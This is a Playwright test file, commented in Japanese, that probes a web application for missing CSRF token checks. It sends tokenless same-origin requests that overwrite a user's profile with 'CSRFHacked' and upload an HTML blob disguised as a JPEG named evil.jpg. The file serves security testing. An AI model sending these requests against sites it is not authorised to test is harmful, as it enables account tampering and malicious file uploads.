/**
 * CSRF: CSRFトークンなしでの状態変更リクエスト
 *
 * 本来はブラウザで別オリジン（攻撃者サイト）からのフォーム自動送信を再現したいが、
 * fetch() はブラウザのCORSで保護されており、対象サーバーがCORSヘッダーを返さない限り
 * 別オリジンからの fetch は（サーバー側のCSRF対策の有無に関わらず）必ず失敗する
 * （PUTはプリフライトで、POSTもレスポンス読み取り時にブロックされる）。
 * そのため「別オリジンを模倣したfetch」ではサーバー側の実際のCSRF対策を検証できない。
 * 代わりに、被害者自身の同一オリジンのセッションから、CSRFトークンを含めずに
 * リクエストを送り、サーバーがトークン無しでも受理してしまうかを直接確認する。
 * curlでは再現できない「ブラウザが自動的にCookieを送信する」挙動の検証という
 * 本来の目的は、同一オリジンでもCSRFトークンさえ付けなければ変わらず検証できる。
 */
import { test } from '@playwright/test';
import { login, ATTACKER_EMAIL, ATTACKER_PASSWORD } from './helpers';

test.describe('CSRF攻撃', () => {

  test('CSRF: プロフィール更新をCSRFトークンなしで実行', async ({ browser }) => {
    const victimCtx = await browser.newContext();
    const victimPage = await victimCtx.newPage();
    await login(victimPage, ATTACKER_EMAIL, ATTACKER_PASSWORD);

    // 被害者のユーザーIDを取得
    await victimPage.goto('/users');
    const userLink = victimPage.locator(`a[href*="/users/"]`).first();
    const userId = (await userLink.getAttribute('href') ?? '/users/1').split('/').pop();
    console.log(`[*] 対象ユーザーID: ${userId}`);

    // 同一オリジン・被害者自身のセッションから、CSRFトークンを付けずにPUT。
    // fetch() の302リダイレクト追従は、POSTと違いPUTのメソッドを変えずに
    // 繰り返すため（更新成功→自分自身へ302→同じPUTを再送…）、
    // redirect:'manual' で追従を止めて結果を直接読む。
    const result = await victimPage.evaluate(async ({ userId }: { userId: string }) => {
      const resp = await fetch(`/users/${userId}`, {
        method: 'PUT',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: 'name=CSRFHacked&bio=compromised',
        credentials: 'same-origin',
        redirect: 'manual',
      });
      // opaqueredirect = リダイレクト応答が返った(=サーバーが受理して302した)
      return resp.type === 'opaqueredirect' ? 'redirect' : resp.status;
    }, { userId: userId ?? '1' });

    console.log(`[*] CSRF リクエスト結果: ${result}`);
    if (result === 'redirect' || result === 200) {
      console.log('[!!!] CSRF成功: CSRFトークンなしでプロフィール更新が通った');
    }

    await victimCtx.close();
  });

  test('CSRF: アバターアップロードをCSRFトークンなしで実行', async ({ browser }) => {
    const victimCtx = await browser.newContext();
    const victimPage = await victimCtx.newPage();
    await login(victimPage, ATTACKER_EMAIL, ATTACKER_PASSWORD);

    await victimPage.goto('/users');
    const userLink = victimPage.locator('a[href*="/users/"]').first();
    const userId = (await userLink.getAttribute('href') ?? '/users/1').split('/').pop();

    // 同一オリジン・被害者自身のセッションから、CSRFトークンを付けずにmultipart POST
    const status = await victimPage.evaluate(async ({ userId }: { userId: string }) => {
      const form = new FormData();
      const blob = new Blob(['<html>test</html>'], { type: 'image/jpeg' });
      form.append('avatar', blob, 'evil.jpg');
      const resp = await fetch(`/users/${userId}/avatar`, {
        method: 'POST',
        body: form,
        credentials: 'same-origin',
      });
      return resp.status;
    }, { userId: userId ?? '1' });

    console.log(`[*] CSRF リクエスト結果: HTTP ${status}`);
    if (status === 200 || status === 302) {
      console.log('[!!!] CSRF: アバターアップロードがCSRFトークンなしで通った');
    }

    await victimCtx.close();
  });
});
